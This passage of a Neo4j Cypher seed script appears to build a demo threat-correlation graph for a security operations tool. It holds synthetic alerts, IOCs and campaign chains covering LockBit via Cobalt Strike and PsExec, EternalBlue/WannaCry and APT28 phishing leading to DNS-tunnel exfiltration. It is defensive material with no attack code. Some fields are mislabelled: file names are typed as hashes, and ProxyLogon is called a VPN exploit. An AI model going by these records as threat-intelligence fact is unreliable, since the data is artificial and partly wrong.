    description: 'Cobalt Strike beacon detected - HTTP C2',
    groups: ['c2', 'cobaltstrike', 'beacon'],
    full_log: 'HTTP GET /beacon.x86.dll to 198.51.100.200 - Malleable C2 profile',
    location: '/var/log/proxy.log',
    source_ip: '10.0.1.5',
    target_host: 'vpn-gateway'
})
MERGE (a12)-[:FROM_AGENT]->(ag5)
MERGE (a12)-[:USES_TECHNIQUE]->(m22)
MERGE (a12)-[:USES_TECHNIQUE]->(m23)
MERGE (a12)-[:USES_MALWARE]->(mw1)
MERGE (a12)-[:HAS_IOC]->(ioc16:IOC {value: '198.51.100.200', type: 'ip', reputation: 'malicious', tags: ['c2', 'cobaltstrike', 'lockbit']})
MERGE (ioc17:IOC {value: 'beacon.x86.dll', type: 'hash', reputation: 'malicious', tags: ['cobaltstrike', 'payload']})
MERGE (a12)-[:HAS_IOC]->(ioc17)

MERGE (a13:Alert {
    id: 'alert-013',
    timestamp: datetime('2024-03-10T03:00:00Z'),
    rule_id: '300003',
    level: 13,
    description: 'Lateral movement via PsExec to file server',
    groups: ['lateral_movement', 'psexec', 'smb'],
    full_log: 'PsExec service installation on fileserver-01 from vpn-gateway',
    location: 'C:\\Windows\\Security\\Operational.evtx',
    source_ip: '10.0.1.5',
    target_host: 'fileserver-01'
})
MERGE (a13)-[:FROM_AGENT]->(ag5)
MERGE (a13)-[:USES_TECHNIQUE]->(m18)
MERGE (a13)-[:USES_TOOL]->(tool3)
MERGE (a13)-[:HAS_IOC]->(ioc18:IOC {value: '10.0.1.5', type: 'ip', reputation: 'suspicious', tags: ['lateral', 'compromised']})

MERGE (a14:Alert {
    id: 'alert-014',
    timestamp: datetime('2024-03-10T04:30:00Z'),
    rule_id: '300004',
    level: 15,
    description: 'LockBit 3.0 ransomware deployment via GPO',
    groups: ['ransomware', 'impact', 'lockbit', 'gpo'],
    full_log: 'Group Policy modified - LockBit executable pushed to all domain computers',
    location: 'C:\\Windows\\Security\\Operational.evtx',
    source_ip: '10.0.1.10',
    target_host: 'dc-01'
})
MERGE (a14)-[:FROM_AGENT]->(ag3)
MERGE (a14)-[:USES_TECHNIQUE]->(m8)
MERGE (a14)-[:USES_TECHNIQUE]->(m25)
MERGE (a14)-[:USES_MALWARE]->(mw10)
MERGE (a14)-[:HAS_IOC]->(ioc19:IOC {value: 'LockBit_ReadMe.txt', type: 'file', reputation: 'malicious', tags: ['ransom_note', 'lockbit']})
MERGE (ioc20:IOC {value: 'lockbit-leak-site.onion', type: 'domain', reputation: 'malicious', tags: ['leak_site', 'lockbit']})
MERGE (a14)-[:HAS_IOC]->(ioc20)

// SCENARIO 4: Lazarus Group - Supply Chain / Watering Hole -> WannaCry-style Worm
MERGE (a15:Alert {
    id: 'alert-015',
    timestamp: datetime('2024-04-05T14:00:00Z'),
    rule_id: '400001',
    level: 14,
    description: 'Watering hole attack - compromised vendor website',
    groups: ['initial_access', 'watering_hole', 'supply_chain'],
    full_log: 'Drive-by download from vendor-updates.example.com - malicious JS injector',
    location: '/var/log/proxy.log',
    source_ip: '198.51.100.150',
    target_host: 'workstation-01'
})
MERGE (a15)-[:FROM_AGENT]->(ag4)
MERGE (a15)-[:USES_TECHNIQUE]->(m1)
MERGE (a15)-[:HAS_IOC]->(ioc21:IOC {value: 'vendor-updates.example.com', type: 'domain', reputation: 'malicious', tags: ['watering_hole', 'lazarus']})
MERGE (ioc22:IOC {value: 'lazarus-loader.dll', type: 'hash', reputation: 'malicious', tags: ['lazarus', 'loader']})
MERGE (a15)-[:HAS_IOC]->(ioc22)

MERGE (a16:Alert {
    id: 'alert-016',
    timestamp: datetime('2024-04-05T14:10:00Z'),
    rule_id: '400002',
    level: 15,
    description: 'EternalBlue exploit attempt - SMBv1 RCE',
    groups: ['exploit', 'worm', 'eternalblue', 'smb'],
    full_log: 'SMBv1 transaction overflow - shellcode execution attempt (CVE-2017-0144)',
    location: '/var/log/suricata.log',
    source_ip: '198.51.100.150',
    target_host: 'workstation-01'
})
MERGE (a16)-[:FROM_AGENT]->(ag4)
MERGE (a16)-[:USES_TECHNIQUE]->(m1)
MERGE (a16)-[:EXPLOITS_CVE]->(cve5)
MERGE (a16)-[:USES_MALWARE]->(mw7)
MERGE (a16)-[:HAS_IOC]->(ioc21)

MERGE (a17:Alert {
    id: 'alert-017',
    timestamp: datetime('2024-04-05T14:15:00Z'),
    rule_id: '400003',
    level: 15,
    description: 'WannaCry ransomware propagation - worm behavior',
    groups: ['ransomware', 'worm', 'propagation', 'wannacry'],
    full_log: 'Multiple SMB connections to random IPs - DoublePulsar backdoor check',
    location: '/var/log/suricata.log',
    source_ip: '10.0.2.100',
    target_host: 'workstation-01'
})
MERGE (a17)-[:FROM_AGENT]->(ag4)
MERGE (a17)-[:USES_TECHNIQUE]->(m18)
MERGE (a17)-[:USES_TECHNIQUE]->(m25)
MERGE (a17)-[:USES_MALWARE]->(mw7)
MERGE (a17)-[:HAS_IOC]->(ioc23:IOC {value: 'WannaCry', type: 'hash', reputation: 'malicious', tags: ['wannacry', 'ransomware']})
MERGE (ioc24:IOC {value: 'wanacry@onion', type: 'domain', reputation: 'malicious', tags: ['c2', 'payment']})
MERGE (a17)-[:HAS_IOC]->(ioc24)

// SCENARIO 5: APT28 - Spearphishing -> Credential Theft -> Lateral -> Data Exfil
MERGE (a18:Alert {
    id: 'alert-018',
    timestamp: datetime('2024-05-12T08:00:00Z'),
    rule_id: '500001',
    level: 13,
    description: 'Spearphishing with credential harvesting page',
    groups: ['phishing', 'credential_harvesting', 'apt28'],
    full_log: 'User submitted credentials to fake OWA login: mail.corp-phish.example.com',
    location: '/var/log/email-gateway.log',
    source_ip: '203.0.113.88',
    target_host: 'workstation-01'
})
MERGE (a18)-[:FROM_AGENT]->(ag4)
MERGE (a18)-[:USES_TECHNIQUE]->(m2)
MERGE (a18)-[:HAS_IOC]->(ioc25:IOC {value: '203.0.113.88', type: 'ip', reputation: 'malicious', tags: ['apt28', 'phishing']})
MERGE (ioc26:IOC {value: 'mail.corp-phish.example.com', type: 'domain', reputation: 'malicious', tags: ['phishing', 'credential_harvest', 'apt28']})
MERGE (a18)-[:HAS_IOC]->(ioc26)

MERGE (a19:Alert {
    id: 'alert-019',
    timestamp: datetime('2024-05-12T08:30:00Z'),
    rule_id: '500002',
    level: 14,
    description: 'Valid account usage - VPN login with stolen credentials',
    groups: ['valid_accounts', 'vpn', 'initial_access'],
    full_log: 'VPN authentication successful for user jsmith from 203.0.113.88',
    location: '/var/log/vpn.log',
    source_ip: '203.0.113.88',
    target_host: 'vpn-gateway'
})
MERGE (a19)-[:FROM_AGENT]->(ag5)
MERGE (a19)-[:USES_TECHNIQUE]->(m3)
MERGE (a19)-[:HAS_IOC]->(ioc25)
MERGE (ioc27:IOC {value: 'jsmith@corp.local', type: 'account', reputation: 'compromised', tags: ['stolen_credentials', 'apt28']})
MERGE (a19)-[:HAS_IOC]->(ioc27)

MERGE (a20:Alert {
    id: 'alert-020',
    timestamp: datetime('2024-05-12T09:00:00Z'),
    rule_id: '500003',
    level: 12,
    description: 'Internal reconnaissance - network scanning from VPN',
    groups: ['discovery', 'scanning', 'reconnaissance'],
    full_log: 'Nmap SYN scan from VPN client - 10.0.0.0/16',
    location: '/var/log/suricata.log',
    source_ip: '10.0.1.5',
    target_host: 'vpn-gateway'
})
MERGE (a20)-[:FROM_AGENT]->(ag5)
MERGE (a20)-[:USES_TECHNIQUE]->(m15)
MERGE (a20)-[:USES_TECHNIQUE]->(m16)
MERGE (a20)-[:HAS_IOC]->(ioc28:IOC {value: '10.0.1.5', type: 'ip', reputation: 'suspicious', tags: ['vpn', 'recon', 'apt28']})

MERGE (a21:Alert {
    id: 'alert-021',
    timestamp: datetime('2024-05-12T10:00:00Z'),
    rule_id: '500004',
    level: 14,
    description: 'Lateral movement via RDP to database server',
    groups: ['lateral_movement', 'rdp', 'database'],
    full_log: 'RDP session from VPN IP to db-server-01 - Administrator account',
    location: 'C:\\Windows\\Security\\Operational.evtx',
    source_ip: '10.0.1.5',
    target_host: 'db-server-01'
})
MERGE (a21)-[:FROM_AGENT]->(ag2)
MERGE (a21)-[:USES_TECHNIQUE]->(m18)
MERGE (a21)-[:HAS_IOC]->(ioc28)

MERGE (a22:Alert {
    id: 'alert-022',
    timestamp: datetime('2024-05-12T11:30:00Z'),
    rule_id: '500005',
    level: 15,
    description: 'Data exfiltration via DNS tunneling',
    groups: ['exfiltration', 'dns', 'c2', 'apt28'],
    full_log: 'High entropy DNS queries to apt28-c2.example.com - data exfil detected',
    location: '/var/log/dns.log',
    source_ip: '10.0.1.51',
    target_host: 'db-server-01'
})
MERGE (a22)-[:FROM_AGENT]->(ag2)
MERGE (a22)-[:USES_TECHNIQUE]->(m22)
MERGE (a22)-[:USES_TECHNIQUE]->(m24)
MERGE (a22)-[:HAS_IOC]->(ioc29:IOC {value: 'apt28-c2.example.com', type: 'domain', reputation: 'malicious', tags: ['c2', 'dns_tunnel', 'apt28', 'exfil']})
MERGE (ioc30:IOC {value: 'stolen_db_dump.sql.gz', type: 'file', reputation: 'malicious', tags: ['exfil', 'database', 'pii']})
MERGE (a22)-[:HAS_IOC]->(ioc30)

// ============================================
// ALERT CORRELATIONS (Link related alerts in attack chains)
// ============================================
// Scenario 1 chain
MERGE (a1)-[:NEXT_IN_CHAIN]->(a2)
MERGE (a2)-[:NEXT_IN_CHAIN]->(a3)
MERGE (a3)-[:NEXT_IN_CHAIN]->(a4)
MERGE (a4)-[:NEXT_IN_CHAIN]->(a5)
MERGE (a5)-[:NEXT_IN_CHAIN]->(a6)

// Scenario 2 chain
MERGE (a7)-[:NEXT_IN_CHAIN]->(a8)
MERGE (a8)-[:NEXT_IN_CHAIN]->(a9)
MERGE (a9)-[:NEXT_IN_CHAIN]->(a10)

// Scenario 3 chain
MERGE (a11)-[:NEXT_IN_CHAIN]->(a12)
MERGE (a12)-[:NEXT_IN_CHAIN]->(a13)
MERGE (a13)-[:NEXT_IN_CHAIN]->(a14)

// Scenario 4 chain
MERGE (a15)-[:NEXT_IN_CHAIN]->(a16)
MERGE (a16)-[:NEXT_IN_CHAIN]->(a17)

// Scenario 5 chain
MERGE (a18)-[:NEXT_IN_CHAIN]->(a19)
MERGE (a19)-[:NEXT_IN_CHAIN]->(a20)
MERGE (a20)-[:NEXT_IN_CHAIN]->(a21)
MERGE (a21)-[:NEXT_IN_CHAIN]->(a22)

// ============================================
// CAMPAIGN GROUPINGS (High-level attack campaigns)
// ============================================
MERGE (camp1:Campaign {id: 'camp-001', name: 'APT29 Supply Chain Campaign', threat_actor: 'APT29', start_date: '2024-01-15', end_date: '2024-01-15', status: 'Completed', description: 'Log4Shell exploit -> Web shell -> Credential theft -> Lateral movement -> Exfiltration'})
MERGE (camp2:Campaign {id: 'camp-002', name: 'FIN7 Phishing to Ransomware', threat_actor: 'FIN7', start_date: '2024-02-20', end_date: '2024-02-20', status: 'Completed', description: 'Phishing -> Emotet -> TrickBot -> Conti Ransomware'})
MERGE (camp3:Campaign {id: 'camp-003', name: 'LockBit RaaS Affiliate Attack', threat_actor: 'LockBit', start_date: '2024-03-10', end_date: '2024-03-10', status: 'Completed', description: 'ProxyLogon VPN exploit -> Cobalt Strike -> PsExec lateral -> LockBit 3.0 via GPO'})
MERGE (camp4:Campaign {id: 'camp-004', name: 'Lazarus Watering Hole + Worm', threat_actor: 'Lazarus', start_date: '2024-04-05', end_date: '2024-04-05', status: 'Completed', description: 'Watering hole -> EternalBlue -> WannaCry propagation'})
MERGE (camp5:Campaign {id: 'camp-005', name: 'APT28 Spearphishing Campaign', threat_actor: 'APT28', start_date: '2024-05-12', end_date: '2024-05-12', status: 'Completed', description: 'Credential phishing -> VPN access -> Recon -> RDP lateral -> DNS exfiltration'})

// Link alerts to campaigns
MATCH (c:Campaign), (a:Alert) WHERE c.id = 'camp-001' AND a.id IN ['alert-001','alert-002','alert-003','alert-004','alert-005','alert-006'] MERGE (c)-[:CONTAINS_ALERT]->(a);
MATCH (c:Campaign), (a:Alert) WHERE c.id = 'camp-002' AND a.id IN ['alert-007','alert-008','alert-009','alert-010'] MERGE (c)-[:CONTAINS_ALERT]->(a);
MATCH (c:Campaign), (a:Alert) WHERE c.id = 'camp-003' AND a.id IN ['alert-011','alert-012','alert-013','alert-014'] MERGE (c)-[:CONTAINS_ALERT]->(a);
MATCH (c:Campaign), (a:Alert) WHERE c.id = 'camp-004' AND a.id IN ['alert-015','alert-016','alert-017'] MERGE (c)-[:CONTAINS_ALERT]->(a);
MATCH (c:Campaign), (a:Alert) WHERE c.id = 'camp-005' AND a.id IN ['alert-018','alert-019','alert-020','alert-021','alert-022'] MERGE (c)-[:CONTAINS_ALERT]->(a);

// ============================================
// CORRELATION QUERY (Used by n8n workflow)
// ============================================
// This query finds historical alerts sharing IOCs with the current alert
// Parameters: $alert_id (string), $iocs (array of strings)
// Returns: Top 10 correlated alerts with shared IOCs and MITRE techniques
//
// MATCH (a:Alert)-[:HAS_IOC]->(ioc)
// WHERE ioc.value IN $iocs AND a.id <> $alert_id
// WITH a, collect(DISTINCT ioc.value) AS shared_iocs
// MATCH (a)-[:USES_TECHNIQUE]->(m:MITRE)
// RETURN a.id AS alert_id, a.timestamp AS timestamp, a.rule_id AS rule_id,
//        a.level AS level, shared_iocs, collect(DISTINCT m.id) AS mitre_techniques
// ORDER BY size(shared_iocs) DESC LIMIT 10

// ============================================
// ADDITIONAL HELPFUL QUERIES FOR SHOWCASE
// ============================================

// Find all techniques used by a threat actor
// MATCH (ta:ThreatActor {id: 'APT29'})-[:USES_TECHNIQUE]->(m:MITRE) RETURN m.id, m.name, m.tactic

// Find all malware used by a threat actor
// MATCH (ta:ThreatActor {id: 'FIN7'})-[:USES_MALWARE]->(mw:Malware) RETURN mw.id, mw.name, mw.type

// Find attack path for an alert
// MATCH (a:Alert {id: 'alert-001'})-[:NEXT_IN_CHAIN*]->(next:Alert) RETURN next.id, next.description

// Find campaigns by threat actor
// MATCH (c:Campaign {threat_actor: 'LockBit'}) RETURN c.name, c.start_date, c.status

// Find IOCs shared across campaigns
// MATCH (a:Alert)-[:HAS_IOC]->(ioc:IOC)
// WITH ioc, count(DISTINCT a) as alert_count, collect(DISTINCT a.id) as alerts
// WHERE alert_count > 1
// RETURN ioc.value, ioc.type, ioc.reputation, alert_count, alerts